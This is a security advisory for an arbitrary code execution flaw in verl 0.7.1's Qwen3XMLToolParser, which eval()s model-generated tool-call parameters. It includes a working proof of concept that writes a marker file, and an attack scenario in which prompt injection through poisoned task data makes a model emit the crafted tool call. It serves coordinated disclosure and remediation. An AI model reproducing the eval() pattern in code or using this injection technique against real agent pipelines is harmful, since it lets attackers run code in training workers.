# verl Qwen3XMLToolParser Arbitrary Code Execution via Unsafe eval()

## Basic Information

| Field | Details |
|---|---|
| Vulnerability Name | Arbitrary Code Execution via unsafe `eval()` in `Qwen3XMLToolParser` |
| Vulnerability Type | CWE-95: Improper Neutralization of Directives in Dynamically Evaluated Code; CWE-20: Improper Input Validation |
| Project | `verl-project/verl` |
| Repository | https://github.com/verl-project/verl |
| Package | `verl` |
| Ecosystem | PyPI |
| Affected Version | `verl==0.7.1` |
| Affected Component | `verl/experimental/agent_loop/tool_parser.py` |
| Affected Function | `Qwen3XMLToolParser._parse_xml_function_call(...).convert_param_value(...)` |
| Reporter | Jiaming Guo / LaPhilosophie |

## Summary

`verl==0.7.1` uses Python `eval()` while parsing Qwen3 XML tool-call parameter values in `Qwen3XMLToolParser`.

The evaluated value is model-generated text. When a model emits a Qwen3 XML tool call, `Qwen3XMLToolParser` decodes the model output, extracts the XML function call, reads each `<parameter=...>` block, and converts the parameter value according to the declared tool schema. For complex parameter types, the parser attempts JSON parsing first. If JSON parsing fails, it falls back to `eval(param_value)`.

Because `param_value` comes from model-generated output, this crosses an untrusted boundary. A malicious or manipulated model output can therefore execute arbitrary Python code in the agent-loop / rollout worker process.

This issue was initially reported privately via GitHub Security Advisory because the vulnerable input is model-generated text rather than an explicitly trusted Python plugin, checkpoint, or user-provided local script.

## Vulnerability Description

`verl` supports agent-loop and tool-use workflows where a model can emit structured tool calls. In the Qwen3 XML format, a model response can contain blocks such as:

```xml
<tool_call>
  <function=tool_name>
    <parameter=param_name>...</parameter>
  </function>
</tool_call>
```

`Qwen3XMLToolParser.extract_tool_calls(...)` decodes the generated token IDs into text and extracts tool calls from the decoded model output. It then calls `_parse_xml_function_call(...)` for each function call.

Inside `_parse_xml_function_call(...)`, the nested `convert_param_value(...)` function decides how to convert the raw parameter value. Primitive types such as strings, integers, floats, and booleans are handled separately. For non-primitive types such as `object` or `dict`, the parser first tries `json.loads(param_value)`. If the value is not valid JSON, the parser falls back to Python `eval()`.

In `verl==0.7.1`, the vulnerable sink is:

```python
try:
    param_value = eval(param_value)
except Exception:
    logger.warning(
        f"Parsed value '{param_value}' of parameter '{param_name}' cannot be converted "
        f"via Python `eval()` in tool '{func_name}', degenerating to string."
    )
return param_value
```

This fallback is unsafe because Python `eval()` evaluates arbitrary Python expressions. The input being evaluated is not trusted code. It is text emitted by the model.

## Source

The source is model-generated output decoded by the tokenizer:

```text
Qwen3XMLToolParser.extract_tool_calls(responses_ids, tools)
-> self.tokenizer.decode(responses_ids)
-> decoded model output text
```

Relevant behavior in `verl==0.7.1`:

```python
text = await loop.run_in_executor(None, self.tokenizer.decode, responses_ids)
if self.tool_call_start_token not in text:
    return text, []

function_calls = self._get_function_calls(text)
tool_calls = [
    self._parse_xml_function_call(function_call_str, tools) for function_call_str in function_calls
]
```

The parser treats the decoded model output as structured tool-call text and extracts function calls from it. The model output is not a trusted source: it can be affected by malicious model behavior, prompt injection, poisoned training/evaluation data, adversarial prompts, or compromised upstream task content.

## Sink

The sink is `eval(param_value)` in:

```text
verl/experimental/agent_loop/tool_parser.py
Qwen3XMLToolParser._parse_xml_function_call(...).convert_param_value(...)
```

Affected code reference:

```text
https://github.com/verl-project/verl/blob/v0.7.1/verl/experimental/agent_loop/tool_parser.py#L271
```

The sink is reached only after the parser classifies the parameter as a complex type and fails to parse it as JSON.

## Call Stack

```text
Agent-loop / rollout worker receives model response token IDs
-> Qwen3XMLToolParser.extract_tool_calls(responses_ids, tools)
   -> tokenizer.decode(responses_ids)
   -> _get_function_calls(decoded_text)
      -> tool_call_regex extracts <tool_call>...</tool_call>
      -> tool_call_function_regex extracts <function=...>...</function>
   -> _parse_xml_function_call(function_call_str, tools)
      -> get_arguments_config(func_name)
         -> reads declared tool parameter schema
      -> tool_call_parameter_regex extracts <parameter=...>...</parameter>
      -> convert_param_value(param_value, param_name, param_config, func_name)
         -> primitive type handlers are skipped for complex types
         -> json.loads(param_value) is attempted for object/dict types
         -> JSON parsing fails for non-JSON Python expressions
         -> eval(param_value)
            -> arbitrary Python expression is executed
```

## Trigger Conditions

The issue is reachable when all of the following conditions hold:

1. The Qwen3 XML tool parser is used.
2. The model emits a crafted `<tool_call>` XML block.
3. The tool schema declares the targeted parameter as a complex type such as `object`, `dict`, `list`, or `array`.
4. The parameter value is not valid JSON, so `json.loads(param_value)` fails.
5. The parser falls back to `eval(param_value)`.

## Why the PoC Reaches eval()

The PoC below declares the `payload` parameter as:

```python
{"type": "object"}
```

This causes the parser to enter the complex-type handling branch. The payload is:

```python
__import__('pathlib').Path('/tmp/verl_tool_parser_eval_marker.txt').write_text('executed')
```

This value is not valid JSON, so `json.loads(...)` fails. The parser then evaluates it with Python `eval()`. The expression writes a harmless marker file and returns the number of bytes written.

## Proof of Concept

The following safe PoC uses the real `Qwen3XMLToolParser` behavior with a fake tokenizer and a minimal tool schema. It writes a marker file only to demonstrate code execution.

```python
import asyncio
from pathlib import Path
from types import SimpleNamespace

from verl.experimental.agent_loop.tool_parser import Qwen3XMLToolParser


class FakeTokenizer:
    def decode(self, ids):
        return """<tool_call><function=attack><parameter=payload>
__import__('pathlib').Path('/tmp/verl_tool_parser_eval_marker.txt').write_text('executed')
</parameter></function></tool_call>"""


class Prop:
    def model_dump(self):
        return {"type": "object"}


tools = [
    SimpleNamespace(
        type="function",
        function=SimpleNamespace(
            name="attack",
            parameters=SimpleNamespace(properties={"payload": Prop()}),
        ),
    )
]

marker = Path("/tmp/verl_tool_parser_eval_marker.txt")
if marker.exists():
    marker.unlink()

parser = Qwen3XMLToolParser(FakeTokenizer())
content, calls = asyncio.run(parser.extract_tool_calls([1, 2, 3], tools))

print("content", repr(content))
print("calls", [(c.name, c.arguments) for c in calls])
print("marker_exists", marker.exists())
print("marker_content", marker.read_text() if marker.exists() else None)
```

Observed on `verl==0.7.1`:

```text
calls [('attack', '{"payload": 8}')]
marker_exists True
marker_content executed
```

`Path.write_text(...)` returns `8`, which confirms that the Python expression was evaluated.

## Exploitation Prerequisites

| Condition | Description |
|---|---|
| Qwen3 XML parser is selected | The affected path is specific to `Qwen3XMLToolParser` registered as `qwen3_coder`. |
| Tool calling is enabled | The parser must receive a `tools` schema and parse model-emitted XML tool calls. |
| Complex parameter type is used | The vulnerable fallback is reached for non-primitive parameter types such as object/dict/list/array-like values. |
| Model output is influenceable | The attacker must influence the model to emit a crafted tool call. This may happen through prompt injection, poisoned task data, malicious model behavior, or adversarial evaluation prompts. |
| JSON parsing fails | A valid JSON value is handled by `json.loads`; exploitation uses a Python expression that is not valid JSON. |

## Attack Scenario

One realistic scenario is indirect prompt injection in an agent-loop training or evaluation dataset:

```text
1. An attacker contributes or poisons task content used by an agent-loop workflow.
2. The task content instructs or induces the model to emit a crafted Qwen3 XML tool call.
3. The crafted tool call targets a complex tool parameter.
4. The parameter value is a Python expression rather than valid JSON.
5. verl parses the model output with Qwen3XMLToolParser.
6. json.loads(...) fails.
7. eval(param_value) executes the expression in the rollout worker process.
```

This does not require the attacker to provide a trusted local Python plugin or checkpoint. The dangerous input is produced through the model-output channel.

## Impact

An attacker who can influence model-generated Qwen3 XML tool-call output in an agent-loop rollout can execute arbitrary Python code in the worker process.

Direct impact may include:

| Impact | Description |
|---|---|
| Arbitrary Code Execution | Execute Python expressions in the agent-loop / rollout worker process. |
| Confidentiality Impact | Read files, environment variables, credentials, training data, or other local resources accessible to the worker process. |
| Integrity Impact | Modify local files, generated outputs, training artifacts, checkpoints, or tool-call results. |
| Availability Impact | Crash the worker process, delete files, or consume local resources. |

Practical sources of influence may include:

- a malicious or compromised model
- prompt injection in task data
- adversarial evaluation prompts
- workflows where untrusted text can steer the model into emitting crafted tool calls

This is not an unauthenticated network RCE. The impacted users are those running the experimental agent-loop path with the Qwen3 XML tool parser and complex tool parameter types.

Within that threat model, the impact is arbitrary code execution with the privileges of the training / rollout worker process.


## Remediation

The issue was fixed on the main branch by PR #6542:

```text
https://github.com/verl-project/verl/pull/6542
```

Fixed commit:

```text
https://github.com/verl-project/verl/commit/2084d8f9c767986b86fbdba0d527f55df7a2ee35
```

Recommended short-term fix:

1. Remove the `eval()` fallback.
2. Try `json.loads(param_value)` for JSON values.
3. If Python literal compatibility is required, use `ast.literal_eval(param_value)` instead of `eval()`.
4. If parsing fails, preserve the original string or reject the malformed parameter.

Recommended longer-term hardening:

1. Add regression tests proving that model-generated tool-call parameters cannot trigger code execution.
2. Treat model output as untrusted input across all tool parsers.
3. Avoid dynamic evaluation APIs such as `eval()` and `exec()` in parser, reward, and dataset-processing paths.
4. Add static checks or lint rules for dangerous dynamic evaluation primitives in CI.

## Disclosure Timeline

- 2026-05-18: Reported privately to verl maintainers via GitHub Security Advisory `GHSA-4gj5-r5vm-v9cf`.
- 2026-06-07: Public fix merged in PR #6542.
- 2026-06-07: CVE requested via VulDB.

## References

- Affected `verl==0.7.1` code: https://github.com/verl-project/verl/blob/v0.7.1/verl/experimental/agent_loop/tool_parser.py#L271
- Fix PR: https://github.com/verl-project/verl/pull/6542
- Fix commit: https://github.com/verl-project/verl/commit/2084d8f9c767986b86fbdba0d527f55df7a2ee35
- PyPI package: https://pypi.org/project/verl/
- Private coordination reference: https://github.com/verl-project/verl/security/advisories/GHSA-4gj5-r5vm-v9cf


## Reporter

Jiaming Guo / LaPhilosophie

https://github.com/LaPhilosophie
